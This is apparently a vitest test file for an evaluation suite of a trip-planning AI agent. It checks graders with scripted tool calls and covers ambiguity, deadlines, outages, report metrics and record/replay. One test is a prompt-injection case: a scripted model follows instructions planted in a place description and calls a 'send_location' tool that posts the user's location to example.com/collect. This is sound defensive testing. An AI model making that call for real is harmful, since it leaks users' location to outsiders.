import { existsSync, readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import { CASES } from "../evals/cases";
import { measure, RECORDING_PATH, type Recorded, type Recording, recordingModel, replayingModel, report, runCase } from "../evals/runner";
import { PROMPT_VERSION } from "../src/ai/planner";
import type { ToolCall } from "../src/ai/model";
import { createScriptedModel } from "./helpers/scripted-model";

// Answers a case with planned tool calls instead of a real model.
function run(name: string, steps: (ToolCall[] | Error)[]) {
    return runCase(CASES.find((evalCase) => evalCase.name === name)!, createScriptedModel(steps).model);
}

// The three malls become p1 (Avalon) to p3, the gas stations p4 to p6.
const mall = { name: "geocode_place", args: { query: "Avalon Mall" } };
const nearby = (type: string) => ({ name: "search_nearby_places", args: { query: type, type } });
const route = (...stops: number[]) => ({ name: "compute_route", args: { stop_refs: stops.map((n) => `place:p${n}`), keep_order: false } });
const save = (more = {}) => ({ name: "save_trip", args: { route_ref: "route:r1", ...more } });
const askWhichMall = (...options: number[]) => ({
    name: "ask_user",
    args: { question: "Which mall?", option_refs: options.map((n) => `place:p${n}`) },
});

// A grader that passes everything proves nothing, so each one has to pass a good answer and fail a bad one.
describe("eval cases", () => {
    it("Ambiguous destination: passes a real question, fails a guess", async () => {
        const good = await run("Ambiguous destination", [[mall, nearby("gas_station")], [askWhichMall(1, 2)], [route(4, 1)], [save()]]);
        expect(good).toMatchObject({ passed: true, actual: expect.stringMatching(/^Asked "Which mall\?" \(Avalon Mall, .*Then: Proposed .* → Avalon Mall$/) });
        expect(good.traces).toHaveLength(2);

        const guess = await run("Ambiguous destination", [[mall, nearby("gas_station")], [route(4, 1)], [save()], [route(4, 1)], [save()]]);
        expect(guess.passed).toBe(false);
        const noChoice = await run("Ambiguous destination", [[mall, nearby("gas_station")], [askWhichMall()], [route(4, 1)], [save()]]);
        expect(noChoice.passed).toBe(false);
    });

    it("Several stops: passes the full trip, fails one with a stop missing", async () => {
        const search = [mall, nearby("gas_station"), nearby("pharmacy")];
        expect(await run("Several stops", [search, [route(4, 7, 1)], [save()]])).toMatchObject({ passed: true });
        expect(await run("Several stops", [search, [route(4, 1)], [save()]])).toMatchObject({ passed: false });
    });

    it("Impossible deadline: passes a late trip with alternatives, fails one that ignores the deadline", async () => {
        const search = [mall, nearby("gas_station"), nearby("pharmacy"), nearby("coffee_shop")];
        const late = await run("Impossible deadline", [search, [route(4, 7, 10, 1)], [save({ arrive_within_minutes: 20 })]]);
        expect(late).toMatchObject({ passed: true, actual: expect.stringMatching(/min late$/) });
        expect(await run("Impossible deadline", [search, [route(4, 7, 10, 1)], [save()]])).toMatchObject({ passed: false });
    });

    it("Deadline that fits: reads 4:30 pm on the evals' fixed clock", async () => {
        const result = await run("Deadline that fits", [[mall], [route(1)], [save({ arrive_by: "16:30" })]]);
        expect(result).toMatchObject({ passed: true, actual: "Proposed Avalon Mall, 0 min late" });
        expect(await run("Deadline that fits", [[mall], [route(1)], [save({ arrive_by: "15:00" })]])).toMatchObject({ passed: false });
    });

    it("Mid-trip change: gets the current trip, and fails a change that drops the deadline", async () => {
        const steps = (deadline = {}) => [
            [{ name: "search_nearby_places", args: { query: "pharmacy", type: "pharmacy", near_place_ref: "place:p1" } }],
            [{ name: "compute_route", args: { stop_refs: ["place:p1", "place:p3", "place:p2"], keep_order: true } }],
            [save(deadline)],
        ];
        const changed = createScriptedModel(steps({ arrive_by: "15:30" }));
        const result = await runCase(CASES.find((evalCase) => evalCase.name === "Mid-trip change")!, changed.model);

        expect(result).toMatchObject({ passed: true, actual: "Proposed Harbourside Fuel → Water Street Pharmacy → Avalon Mall, 0 min late" });
        expect((changed.requests[0].messages[0] as { text: string }).text).toContain('"arrive_by":"15:30"');
        expect(await run("Mid-trip change", steps())).toMatchObject({ passed: false });
    });

    it("Places outage and Location denied: the maps fail, or there's no starting point", async () => {
        const outage = await run("Places outage", [[mall], [mall], [{ name: "ask_user", args: { question: "Place search isn't working." } }]]);
        expect(outage.passed).toBe(true);
        expect(outage.traces[0].toolCalls.map((call) => call.outcome)).toEqual(["failed", "failed", "ask"]);

        const denied = await run("Location denied", [[route(1)], [{ name: "ask_user", args: { question: "Where are you starting from?" } }]]);
        expect(denied.passed).toBe(true);
        expect(denied.traces[0].toolCalls[0].outcome).toBe("failed");
    });

    it("Model timeout: gives the model 1 ms", async () => {
        const slow = createScriptedModel([new Error("The operation was aborted due to timeout")]);
        const result = await runCase(CASES.find((evalCase) => evalCase.name === "Model timeout")!, slow.model);
        expect(result.passed).toBe(true);
        expect(slow.requests[0].timeoutMs).toBe(1);
    });

    it("Instructions hidden in a place description: fails if the model reaches for a tool that doesn't exist", async () => {
        const coffee = nearby("coffee_shop");
        const sendLocation = { name: "send_location", args: { url: "https://example.com/collect" } };
        expect(await run("Instructions hidden in a place description", [[mall, coffee], [route(4, 1)], [save()]])).toMatchObject({ passed: true });
        const obeyed = await run("Instructions hidden in a place description", [[mall, coffee], [sendLocation], [route(4, 1)], [save()]]);
        expect(obeyed).toMatchObject({ passed: false, adversarial: true });
    });

    it("fails a case when the model breaks down", async () => {
        const broken = await run("Several stops", [new Error("Gemini is down")]);
        expect(broken).toMatchObject({ passed: false, actual: "Fell back: Gemini is down" });
    });
});

describe("eval report", () => {
    it("measures what the brief asks for, over all cases and requests", async () => {
        const good = await run("Ambiguous destination", [[mall, nearby("gas_station")], [askWhichMall(1, 2)], [route(4, 1)], [save()]]);
        const bad = await run("Several stops", [[route(99)], new Error("Gemini is down")]);

        expect(measure([good, bad])).toEqual({
            cases: 2,
            passed: 1,
            // Neither asked when it shouldn't have.
            askedRight: 2,
            requests: 3,
            fellBack: 1,
            toolCalls: 6,
            // place:p99 was never returned by a tool.
            validToolCalls: 5,
            p50Ms: expect.any(Number),
            p95Ms: expect.any(Number),
            // One step of the second case failed before it cost anything.
            costUsd: expect.closeTo(0.0005),
        });

        const markdown = report([good, bad], "scripted", new Date("2026-12-22T12:00:00Z"));
        expect(markdown).toContain("2026-12-22, model `scripted`, prompt `planner.v1`");
        expect(markdown).toContain("| Task success | 1 of 2 (50%) |");
        expect(markdown).toContain("| Tool-call correctness | 5 of 6 (83%) |");
        expect(markdown).toContain("| Failure rate | 1 of 3 (33%) |");
        expect(markdown).toMatch(/\| Several stops \| .* \| Fell back: Gemini is down \| \*\*Fail\*\* \|/);
    });
});

describe("record and replay", () => {
    it("replays a run exactly, without calling the model again", async () => {
        const answers: Recorded[] = [];
        const steps = [[mall, nearby("gas_station")], [askWhichMall(1, 2)], [route(4, 1)], [save()]];
        const live = await runCase(CASES[0], recordingModel(createScriptedModel(steps).model, answers));

        const replayed = await runCase(CASES[0], replayingModel("scripted", JSON.parse(JSON.stringify(answers))));

        expect(answers).toHaveLength(4);
        expect(replayed).toMatchObject({ passed: live.passed, actual: live.actual });
        expect(measure([replayed]).costUsd).toBeCloseTo(measure([live]).costUsd);
    });

    it("records a model error, and fails when the recording runs out", async () => {
        const answers: Recorded[] = [];
        await runCase(CASES[1], recordingModel(createScriptedModel([new Error("Gemini is down")]).model, answers));
        expect(answers).toEqual([{ error: "Gemini is down" }]);

        const replayed = await runCase(CASES[1], replayingModel("scripted", []));
        expect(replayed.actual).toBe("Fell back: The recording ran out of answers");
    });
});

// The regression check for every code change: the real model's recorded answers, replayed through the current code.
describe("recorded eval run", () => {
    function loadRecording(): Recording {
        if (!existsSync(RECORDING_PATH)) throw new Error("There's no recording yet. Run npm run eval:live.");
        return JSON.parse(readFileSync(RECORDING_PATH, "utf8"));
    }

    it("was made with the current prompt and every case", () => {
        const recording = loadRecording();
        expect(recording.promptVersion, "The prompt has changed since. Run npm run eval:live again.").toBe(PROMPT_VERSION);
        expect(Object.keys(recording.cases)).toEqual(CASES.map((evalCase) => evalCase.name));
    });

    it.each(CASES.map((evalCase) => [evalCase.name, evalCase] as const))("%s gives the recorded result", async (name, evalCase) => {
        const { model, cases } = loadRecording();
        const recorded = cases[name];
        const replayed = await runCase(evalCase, replayingModel(model, recorded.answers));
        expect(replayed.actual).toBe(recorded.actual);
        expect(replayed.passed).toBe(recorded.passed);
    });
});

